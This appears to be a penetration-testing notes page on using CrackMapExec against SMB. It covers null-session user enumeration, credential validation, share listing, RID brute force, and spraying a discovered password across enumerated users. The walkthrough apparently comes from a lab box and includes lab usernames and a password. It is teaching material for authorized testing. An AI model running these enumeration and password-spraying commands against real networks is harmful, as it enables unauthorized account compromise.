---
icon: network-wired
description: SMB enumeration with CrackMapExec for hosts, users, credentials, shares, elevated access, and RID brute force.
layout:
  description:
    visible: false
---

# CrackMapExec (SMB Tool)

> CrackMapExec (CME) is a post-exploitation security auditing tool for Active Directory environments. It validates credentials, enumerates SMB exposure, detects common weaknesses, and can execute remote commands when sufficient privileges are available.

### **System enumeration**

To identify systems on the network and discover the domain name:

```bash
crackmapexec smb 10.10.10.10
```

This provides information about the target SMB server, including the domain and available services.

<figure><img src="../../.gitbook/assets/image (1643).png" alt=""><figcaption></figcaption></figure>

#### User enumeration

```bash
crackmapexec smb 10.10.10.10 -u '' -p '' --users
```

### **Credential validation**

To check if a user/password pair is valid:

```bash
crackmapexec smb 10.10.10.10 -u '<user>' -p '<password>'
```

If the credentials are correct, CME will confirm access to the target system.

<figure><img src="../../.gitbook/assets/image (1652).png" alt=""><figcaption></figcaption></figure>

### **Credential validation with elevated access (PWNED)**

If the user belongs to the **Remote Management Users** group, the account can connect directly to the target system. To validate these credentials:

```bash
crackmapexec smb 10.10.10.10 -u '<user>' -p '<password>'
```

A response indicating PWNED access means that the user has elevated permissions, potentially allowing remote execution.

<figure><img src="../../.gitbook/assets/image (2103).png" alt=""><figcaption></figcaption></figure>

### **Share and permission enumeration**

To explore the permissions and network shares accessible with the credentials provided:

```bash
crackmapexec smb 10.10.10.10 -u '<user>' -p '<password>' --shares
```

This displays the available shares and permissions associated with the user.

<figure><img src="../../.gitbook/assets/image (1654).png" alt=""><figcaption></figcaption></figure>

### RID brute force

#### To identify domain users, launch a RID brute force attack:

```bash
crackmapexec smb 10.10.11.35 -u 'Guest' -p "" --rid-brute
```

> The `--rid-brute` parameter performs a **brute force attack** against **RIDs (Relative Identifiers)** in a Windows domain. A RID is part of a Windows security identifier and is commonly used to identify user and group accounts.

<figure><img src="../../.gitbook/assets/{2A5D72BB-3931-490A-A31B-C3A9D1B42C52}.png" alt=""><figcaption></figcaption></figure>

Here is the list of users found:

```
Administrator
Guest
krbtgt
CICADA-DC$
john.smoulder
sarah.dantelia
michael.wrightson
david.orelious
emily.oscars
```

#### User validation

Test the discovered password against all enumerated users:

```bash
crackmapexec smb 10.10.11.35 -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
```

The user **michael.wrightson** uses this password.

<figure><img src="../../.gitbook/assets/image (807).png" alt=""><figcaption></figcaption></figure>
